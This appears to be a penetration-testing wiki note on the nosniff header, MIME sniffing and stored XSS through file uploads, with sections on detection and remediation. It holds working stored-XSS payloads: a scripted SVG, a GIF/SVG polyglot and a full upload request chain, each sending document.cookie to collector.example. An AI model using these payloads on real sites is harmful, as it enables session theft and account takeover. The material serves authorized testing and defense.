# X-Content-Type-Options and Sniffing

`X-Content-Type-Options: nosniff` tells the browser to believe the `Content-Type` a server declared instead of guessing the type from the bytes — which matters because that guess is what turns a file a user uploaded into a script the browser executes.

> [!warning] Authorized use only
> The uploads below are live stored-XSS payloads. Build and fire them against your own lab targets, or against an application named in a signed engagement scope with upload testing explicitly permitted. A polyglot that renders as HTML on a shared file host affects every user who opens it, so use a payload that calls back to your own collector and nothing more, and remove the uploaded artefact when you are done.

---

## Overview

MIME sniffing is a compatibility behaviour: browsers historically had to cope with servers that declared the wrong type, or none at all, so they inspected the first bytes and decided for themselves. The rules are standardised in the WHATWG [MIME Sniffing](https://mimesniff.spec.whatwg.org/) specification. `nosniff` is the opt-out.

The header has exactly one value and no parameters:

```http
X-Content-Type-Options: nosniff
```

Per [MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Content-Type-Options), it does two distinct things:

1. *"For requests with a destination of `"script"` or `"style"`, the browser blocks the response if the MIME type doesn't match an expected type (a JavaScript MIME type for scripts, or `text/css` for stylesheets)."*
2. *"For other response types, including navigations to a new HTML document, the browser uses the supplied `Content-Type` as-is instead of examining the content to infer the type."*

Those two effects have very different security value, and a report that conflates them is imprecise. Effect (1) is a hard block on a specific confusion. Effect (2) only helps when the declared `Content-Type` is *correct*, which MDN spells out: *"Site security testers usually expect this header to be set (and that the `Content-Type` header is correctly set for all resources)."*

That parenthetical is the whole note. **`nosniff` is not a control on its own; it is the second half of a control whose first half is a correct `Content-Type`.** An application that serves user uploads as `text/html` is fully exploitable with `nosniff` set on every route.

---

## How It Works

### What the browser actually does — measured

All results below are from **Chrome 151** against local lab origins. Behaviour is versioned and differs between engines, so re-measure rather than quoting these numbers at a client on a different stack.

**Subresource case: a script with the wrong MIME type.**

A page loads `<script src="/evil.js"></script>` and the server answers with `Content-Type: text/plain`.

Without `nosniff`:

```text
[LOG] SCRIPT EXECUTED @ http://127.0.0.1:8196/evil.js:0
```

With `X-Content-Type-Options: nosniff` on the same response:

```text
[ERROR] Refused to execute script from 'http://127.0.0.1:8196/nosniff/evil.js'
        because its MIME type ('text/plain') is not executable,
        and strict MIME type checking is enabled.
```

That is the header doing real work: the response was still fetched, and the browser refused to hand it to the JavaScript parser. The same applies to a stylesheet whose type is not `text/css`.

**Navigation case: what a browser will and will not sniff into HTML.**

The same HTML body — `<h1>SNIFFED AS HTML</h1><script>console.log('XSS-FIRED')</script>` — served four ways, navigated to directly:

| Declared `Content-Type` | Chrome 151 result |
| --- | --- |
| *(header absent entirely)* | Sniffed as HTML, rendered, **`XSS-FIRED` logged** |
| `text/plain` | Rendered as plain text; no script execution |
| `application/octet-stream` | Downloaded, not rendered |
| `image/svg+xml` | Rendered as an image document, **script executed** — see below |

This is the correction to a piece of received wisdom that is still repeated in checklists. Modern Chromium does **not** sniff `text/plain` into HTML on navigation; that was Internet Explorer behaviour, and repeating it as current fact is a credibility risk. What modern browsers *do* sniff is a response with **no `Content-Type` at all**, which is exactly what a naive file handler emits:

```python
# The bug: a download handler that never sets a type.
self.send_response(200)
# no send_header("Content-Type", ...) — the browser now decides
self.send_header("Content-Length", str(len(data)))
self.end_headers()
self.wfile.write(data)
```

That response with `nosniff` set would be typed as nothing and not rendered as HTML. That response *without* `nosniff` executes attacker script on the application's origin.

### The SVG hole that `nosniff` does not close

SVG is an XML document format that can contain `<script>`. Served with its own correct type, navigated to directly, it executes script on the serving origin — and `nosniff` is irrelevant because the type is not being guessed. Verified in Chrome 151 against a response carrying **both** `Content-Type: image/svg+xml` and `X-Content-Type-Options: nosniff`:

```text
[LOG] SVG-SCRIPT-EXECUTED @ http://127.0.0.1:8186/u.svg:1
```

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <script>fetch('https://collector.example/?c=' + document.cookie)</script>
  <circle cx="50" cy="50" r="40"/>
</svg>
```

An "images only" upload filter that accepts SVG has accepted an HTML-equivalent document. This is the most common way the sniffing conversation goes wrong in a report: the tester recommends `nosniff`, the developer sets `nosniff`, and the SVG payload still fires. See [[Upload-Filter-Bypass]] and [[Polyglot-Files]].

### Related mechanisms often confused with `nosniff`

| Mechanism | What it does | What it does **not** do |
| --- | --- | --- |
| `X-Content-Type-Options: nosniff` | Stops type guessing; blocks wrong-typed script/style | Nothing if the declared type is `text/html` or `image/svg+xml` |
| `Content-Disposition: attachment` | Forces a download instead of rendering | Nothing about the file's contents |
| Cross-Origin Read Blocking / Opaque Response Blocking | Browser-internal blocking of cross-origin responses whose type says they are not legitimate subresources; `nosniff` strengthens it | Not a header you set; not a substitute for CORP |
| [[Cross-Origin-Isolation-Headers]] `CORP` | Controls who may embed the resource | Nothing about how it is interpreted on your own origin |
| Serving uploads from a separate origin | Removes the payload's access to the application's cookies and DOM | Nothing about whether the file renders |

Verified: adding `Content-Disposition: attachment; filename="u.svg"` to the same scripted SVG response caused Chrome 151 to download the file rather than render it — the script never ran. That is the remediation with the highest reliability, because it does not depend on the type being right.

---

## Finding It

### Where the header actually needs to be

Not on `/`. On the routes that serve bytes a user supplied:

```bash
for p in /uploads/test.txt /files/download?id=1 /avatar/1 /export.csv /static/app.js /api/me; do
  printf '%-28s ' "$p"
  curl -sS -o /dev/null -D - -m 10 "https://target.example$p" | tr -d '\r' \
    | grep -iE '^(content-type|x-content-type-options|content-disposition)' | paste -sd'; ' - \
    || echo '(no headers read)'
done
```

Three things to read off each line, in this order:

1. **Is there a `Content-Type` at all?** A missing type is the sniffing bug. This outranks the `nosniff` question.
2. **Is the type correct for the bytes?** A `.txt` upload served as `text/html` is exploitable regardless of `nosniff`.
3. **Is `nosniff` present?** Only now does the header matter.

### Test the type the server chooses for content it did not expect

Upload a file whose extension and content disagree and read back what the server declares. This one request usually settles the whole question:

```bash
# Upload an HTML body with an image extension
curl -sS -F 'file=@poc.html;filename=poc.png;type=image/png' \
     -b 'session=REPLACE_WITH_YOUR_OWN' https://target.example/upload

# Then read what comes back out
curl -sS -D - -o /dev/null https://target.example/uploads/poc.png | tr -d '\r' \
  | grep -iE '^(content-type|x-content-type-options|content-disposition)'
```

| Response | Meaning |
| --- | --- |
| `Content-Type: image/png` + `nosniff` | Correctly typed and pinned. Move on. |
| `Content-Type: image/png`, no `nosniff` | Sniffable in some engines; worth a proof, lower confidence |
| No `Content-Type` | Sniffable — high-value, test it in a browser now |
| `Content-Type: text/html` | Stored XSS regardless of `nosniff`. This is the finding. |
| `Content-Type` echoing the multipart `type=` you sent | **Attacker-controlled type** — the strongest variant; you choose `text/html` |

That last row is the one to hunt for. If the handler stores the client-supplied MIME type and replays it on download, `nosniff` is decoration: you simply declare `text/html` yourself.

### Confirm in a browser, not in `curl`

`curl` does not sniff, render or execute. The finding is only real once an engine renders it. Navigate to the URL with DevTools open and read the console — the two strings to look for are the refusal message quoted above (the header worked) and your own payload's log line (it did not).

A minimal lab you can stand up in one file to reproduce every case in this note:

```python
# sniff.py — serve the same bytes under different type declarations
import http.server, socketserver

HTML = b"<html><body><h1>SNIFFED AS HTML</h1><script>console.log('XSS-FIRED')</script></body></html>"

class H(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        p = self.path.split("?")[0]
        self.send_response(200)
        if   p == "/none":  pass                                                     # no Content-Type
        elif p == "/plain": self.send_header("Content-Type", "text/plain")
        elif p == "/octet": self.send_header("Content-Type", "application/octet-stream")
        elif p == "/html":  self.send_header("Content-Type", "text/html")
        if "ns" in self.path:
            self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Content-Length", str(len(HTML)))
        self.end_headers()
        self.wfile.write(HTML)
    def log_message(self, *a):
        pass

socketserver.TCPServer(("127.0.0.1", 8195), H).serve_forever()
```

### Check the static handler separately

Headers set in application middleware frequently do not reach files served by the web server directly. Compare a dynamic route with a static one, and remember the nginx trap: an `add_header` inside a `location {}` discards every `add_header` inherited from `server {}` for that route. The `/static/` and `/uploads/` locations are exactly where someone adds a `Cache-Control` and silently drops `nosniff`.

---

## Exploitation

### The chain: upload → sniff → stored XSS

The full sequence, with the decision point at each step.

**1. Get the bytes accepted.** The filter is usually extension- or magic-byte-based. A polyglot satisfies both: a file that is a valid GIF *and* valid HTML.

```text
GIF89a/*<svg/onload=fetch('https://collector.example/?c='+document.cookie)>*/=1;
```

`GIF89a` is the magic number an image validator checks; everything after it is markup a sniffing HTML parser will act on. Depth on constructing these is in [[Polyglot-Files]] and [[Upload-Filter-Bypass]].

**2. Get it served back on the application's origin.** If uploads are served from a separate origin, the payload runs but has no access to the application's cookies or DOM, and the finding drops sharply in severity. Check the URL the file comes back on before writing it up.

**3. Get the browser to interpret it as HTML.** Three routes, in descending order of how often they work:

- The response declares `text/html` (misconfigured handler, or attacker-supplied MIME type stored and replayed).
- The response declares **nothing**, and no `nosniff` — the browser sniffs, verified above.
- The response declares `image/svg+xml` and the payload is an SVG — `nosniff` does not help, verified above.

**4. Deliver the URL.** Direct navigation, or embedded in an `<iframe>` on a page the victim visits. If the response carries `Content-Disposition: attachment`, none of this renders and the chain stops.

Complete exchange for the sniffing variant:

```http
POST /upload HTTP/1.1
Host: target.example
Cookie: session=REDACTED
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="file"; filename="notes.txt"
Content-Type: text/plain

<html><body><script>
fetch('https://collector.example/?c=' + encodeURIComponent(document.cookie));
</script></body></html>
------b--
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"url":"/uploads/9f2c/notes.txt"}
```

```http
GET /uploads/9f2c/notes.txt HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Length: 108
Server: nginx

<html><body><script>…</script></body></html>
```

No `Content-Type`, no `X-Content-Type-Options`. Navigating to that URL in Chrome 151 executes the script on `target.example` with the victim's session cookie in scope — the same mechanism as the `/none` row in the table above.

### Variant: wrong-typed script inclusion

Where the application loads a script from a path a user can influence — a themes directory, a plugin folder, a user-configurable CDN path — a response typed `text/plain` still executes without `nosniff`. This is a quieter route to the same place and it bypasses upload validation entirely, because the file never had to look like a script to the uploader.

### Variant: stylesheet confusion

`nosniff` also blocks a `<link rel=stylesheet>` whose type is not `text/css`. Without it, an attacker-controlled response loaded as a stylesheet becomes a CSS-based data-exfiltration primitive — attribute selectors that fire background-image requests per matched character. Lower impact than script execution, but it is a real channel and it is closed by the same one-word header.

### What does not work

Be precise about the negatives; overclaiming here is easy:

- `text/plain` does **not** sniff into HTML on navigation in current Chromium. Do not write a report that says it does.
- `nosniff` does **not** stop an SVG, an HTML file typed `text/html`, or any correctly-typed dangerous format.
- `nosniff` does **not** stop the file being downloaded and opened locally, where it runs on a `file://` origin.
- `nosniff` is **not** an access control. It says nothing about who may fetch the resource.

---

## Impact

| Scenario | What the attacker gains | Typical severity |
| --- | --- | --- |
| Upload served on the app origin with no `Content-Type` and no `nosniff` | Stored XSS on the application origin — session theft, account takeover | High |
| Upload handler stores and replays the client-supplied MIME type | Stored XSS regardless of `nosniff`; attacker simply declares `text/html` | High |
| SVG upload accepted and rendered on the app origin | Stored XSS; `nosniff` provides no protection | High |
| Attacker-influenced script path served as `text/plain`, no `nosniff` | Script execution without touching the upload path | High |
| Uploads served from a separate, cookieless origin, no `nosniff` | Payload runs, but with no access to the app's session or DOM | Low to medium |
| `nosniff` missing on JSON API responses | Marginal — hardens against cross-site script inclusion of legacy formats | Low |
| `nosniff` missing on a correctly-typed static site with no uploads | Hardening gap | Informational |

The severity is set by **the origin the file is served from and the type the server declares**, not by the header. Two applications both missing `nosniff` can be a critical stored XSS and an informational note.

---

## Detection

- **Alert on responses leaving the upload handler with no `Content-Type`.** This is a single, cheap, high-signal rule at the edge, and it catches the exploitable case directly rather than the header proxy for it.
- **Alert on `text/html` from an upload path.** No user-supplied file should ever be served as HTML from an application origin. Make it a hard rule in the reverse proxy and log every violation; a hit is either an attack or a serious regression.
- **Log the declared type alongside the stored type.** If the handler records the client-supplied MIME type, comparing it to the type the server later emits shows immediately whether it is being replayed.
- **Watch for navigations to upload URLs with `Sec-Fetch-Dest: document`.** Uploaded files are normally fetched as `image`, or downloaded. A top-level navigation to `/uploads/…` is either a user clicking a link or someone testing a payload; combined with [[Fetch-Metadata-Headers]] this is a rule you can act on.
- **Scan stored files, not just the request.** Grep uploaded content for `<script`, `<svg`, `onload=`, and `javascript:` on a schedule. A polyglot passes the upload validator by construction; it does not pass a content scan.
- **CSP violation reports name the origin.** A `script-src` violation whose blocked URI is your own `/uploads/` path is a stored-XSS attempt already in progress; see [[Content-Security-Policy]].
- **Assert `nosniff` in CI on the static and upload handlers specifically.** Those are the two routes where middleware headers do not reach, and asserting on `/` proves nothing about them.

---

## Remediation

The ordering matters: `nosniff` is the fourth item, not the first, because the first three fix the class and it only hardens it.

1. **Serve user-supplied files from a separate origin.** A distinct hostname with no application cookies and no shared session turns stored XSS in an upload into a self-XSS on a sandbox domain. This is the single most effective change and it survives every filter bypass.
2. **Force downloads for anything the application does not need to render.**

```nginx
location /uploads/ {
    add_header X-Content-Type-Options "nosniff" always;
    add_header Content-Disposition "attachment" always;
    add_header Content-Security-Policy "default-src 'none'; sandbox" always;
    add_header Cache-Control "no-store" always;
    # Every header this route needs must be listed here: a nested add_header
    # discards all add_header directives inherited from the parent block.
    types { }                       # do not map extensions to types here
    default_type application/octet-stream;
}
```

Verified: with `Content-Disposition: attachment`, Chrome 151 downloaded a scripted SVG rather than rendering it, and the script did not run.

3. **Set a correct, server-decided `Content-Type` on every response.** Never store and replay the client-supplied MIME type from a multipart part. Derive the type from server-side inspection, and map it through a small allowlist:

```php
<?php
// Server-decided type from a fixed allowlist; the client's declared type is discarded.
$allowed = [
    'image/png'  => 'png',
    'image/jpeg' => 'jpg',
    'image/gif'  => 'gif',
    'application/pdf' => 'pdf',
];

$detected = (new finfo(FILEINFO_MIME_TYPE))->file($storedPath);

if (!isset($allowed[$detected])) {
    http_response_code(415);
    exit('Unsupported media type');
}

header('Content-Type: ' . $detected);
header('X-Content-Type-Options: nosniff');
header('Content-Disposition: attachment; filename="download.' . $allowed[$detected] . '"');
header('Content-Security-Policy: default-src \'none\'; sandbox');
readfile($storedPath);
```

Note that `finfo` reports the *sniffed* type of the stored bytes, so a polyglot may report `image/gif` legitimately — which is precisely why steps 1 and 2 carry the load and this step is validation, not the whole control.

4. **Set `X-Content-Type-Options: nosniff` globally**, at the edge, with `always` on Apache and on every nginx `add_header`. It costs nothing, has no compatibility risk, and closes the wrong-typed script and stylesheet cases outright.

```apache
Header always set X-Content-Type-Options "nosniff"
```

5. **Reject SVG uploads, or neutralise them.** If SVG must be accepted, either convert it to a raster format server-side, or sanitise it with a dedicated SVG sanitiser that strips `<script>`, event-handler attributes, `<foreignObject>` and external references — an HTML sanitiser is not sufficient. Serving it with `Content-Disposition: attachment` and `CSP: sandbox` is the belt-and-braces version.
6. **Add a restrictive CSP on the upload path.** `default-src 'none'; sandbox` means even a rendered payload cannot fetch, load or exfiltrate. See [[Content-Security-Policy]].
7. **Do not report `nosniff` alone as the fix.** Every remediation section that stops at "set `X-Content-Type-Options: nosniff`" leaves the SVG and `text/html` cases wide open, and the developer will believe the issue is closed.

---

## References

- [MDN — X-Content-Type-Options](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Content-Type-Options)
- [MDN — Content-Type](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Type)
- [MDN — Content-Disposition](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Disposition)
- [WHATWG — MIME Sniffing Standard](https://mimesniff.spec.whatwg.org/)
- [MDN — MIME types (IANA media types)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/MIME_types)
- [OWASP Cheat Sheet Series — File Upload](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP Secure Headers Project](https://owasp.org/www-project-secure-headers/)

---

## Related

- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — the sub-module hub that indexes every header note.
- [[File-Upload-Vulnerabilities]] — the vulnerability class this header partially mitigates.
- [[Upload-Filter-Bypass]] — getting the bytes past the validator in the first place.
- [[Polyglot-Files]] — files that are simultaneously a valid image and valid markup.
- [[Server-Config-File-Upload]] — the other upload-to-execution route, via `.htaccess` and friends.
- [[Cross-Site-Scripting(XSS)]] — what a sniffed upload becomes.
- [[Content-Security-Policy]] — the control that contains a payload that does render.
- [[Cross-Origin-Isolation-Headers]] — `CORP`, which governs who may embed the resource rather than how it is typed.
- [[Fetch-Metadata-Headers]] — detecting document navigations to upload paths.
- [[Analyse-HTTP-Response-Security-Headers]] — enumerating this header across the routes where it matters.
